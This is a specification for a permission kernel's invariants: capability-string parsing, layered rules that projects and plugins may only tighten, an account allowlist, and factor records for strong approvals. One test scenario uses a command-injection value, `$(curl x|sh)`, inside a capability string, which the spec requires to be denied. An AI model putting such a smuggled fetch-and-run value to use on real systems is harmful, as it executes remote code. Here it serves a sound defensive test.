# kernel-invariants Specification

## Purpose
The thin, non-replaceable cylinder kernel rules that hold whatever plugins are installed: plugins may tighten a policy decision but never loosen it, `strong` needs a factor record, accounts are allowlisted, and the policy and approval services cannot be swapped without the owner's explicit consent.

## Requirements

### Requirement: Capability strings
The kernel SHALL parse capabilities of the form `provider:resource#access`, where provider and access are non-empty and use `[a-z0-9-]` (access may also contain `=` and `[a-z]` values such as `write`), and resource is non-empty, at most 256 characters and uses only `[A-Za-z0-9._/-]`. A capability that does not parse SHALL be denied before any plugin sees it.

#### Scenario: Hostile resource rejected
- **WHEN** the kernel decides `deploy-box:$(curl x|sh)#run`
- **THEN** the verdict is deny with a parse error and no plugin is asked

### Requirement: Layered rule floor
The kernel SHALL compute a floor verdict for a capability from three rule layers in order built-in, owner, project; the owner layer's matching rule SHALL replace the built-in one. Verdicts are ordered `auto` < `word` < `strong` < `deny`. A capability no rule matches SHALL get the built-in fallback, which in this phase is `strong`.

#### Scenario: Owner replaces built-in
- **WHEN** the built-in rule for a capability is `word` and the owner rule is `auto`
- **THEN** the floor is `auto`

#### Scenario: Unmatched capability
- **WHEN** no layer has a rule matching the capability
- **THEN** the floor is `strong`

### Requirement: Project rules tighten only
A project rule SHALL apply when it is stricter than the owner-resolved verdict. A looser project rule SHALL be ignored unless the project layer was accepted, and SHALL never loosen an owner rule marked `locked`.

#### Scenario: Looser project rule ignored
- **WHEN** the owner rule is `strong` and an unaccepted project rule says `auto`
- **THEN** the floor is `strong`

#### Scenario: Stricter project rule applies
- **WHEN** the owner rule is `auto` and the project rule says `word`
- **THEN** the floor is `word`

#### Scenario: Locked rule wins
- **WHEN** the owner rule is `strong` and `locked`, and the project layer is accepted with an `auto` rule
- **THEN** the floor is `strong`

### Requirement: Plugins may only tighten the decision
The kernel SHALL decide by the rules alone. An installed plugin SHALL take part only through its guard, which is asked after the rules, and the final verdict SHALL be the stricter of both (see `plugin-guards` in the change `plugin-grants`).

#### Scenario: Plugin returns auto for a strong capability
- **WHEN** a guard answers `auto` for a capability whose floor is `strong`
- **THEN** the final verdict is `strong`

#### Scenario: Plugin tightens
- **WHEN** a guard answers `deny` for a capability whose floor is `auto`
- **THEN** the final verdict is `deny`

### Requirement: Account allowlist
When the owner config lists allowed accounts for a provider under `[kernel.accounts]`, a capability of that provider whose resource's first path segment is not listed SHALL be denied.

#### Scenario: Unlisted account denied
- **WHEN** `[kernel.accounts] github = ["acme"]` and the capability is `github:other/repo#contents=write`
- **THEN** the verdict is deny

### Requirement: Strong requires a factor record
An approval of a `strong` verdict SHALL be accepted only with a factor record naming the factor that verified the owner; an approval of a `word` verdict SHALL require the recorded quote. `deny` SHALL never be approvable.

#### Scenario: Strong without factor refused
- **WHEN** an approval for a `strong` verdict carries no factor record
- **THEN** the kernel refuses it
